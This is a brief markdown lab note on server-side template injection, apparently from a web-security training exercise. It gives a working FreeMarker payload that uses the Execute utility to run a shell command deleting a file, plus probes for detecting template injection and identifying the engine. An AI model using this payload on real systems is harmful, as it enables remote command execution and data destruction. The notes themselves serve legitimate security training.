# Server-side template injection

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| SSTI using documentation | product "Template" field (FreeMarker) | `${"freemarker.template.utility.Execute"?new()("rm morale.txt")}` | FreeMarker's documented `Execute` utility runs OS commands; the field is rendered server-side |

## Notes

- Detect first: `${7*7}` (or `{{7*7}}`) rendering `49` confirms SSTI and hints the engine.
- Identify the engine, then read its docs for a built-in that reaches code/OS (here FreeMarker's `Execute`).
- `?new()` instantiates the utility class; the string arg is the shell command.
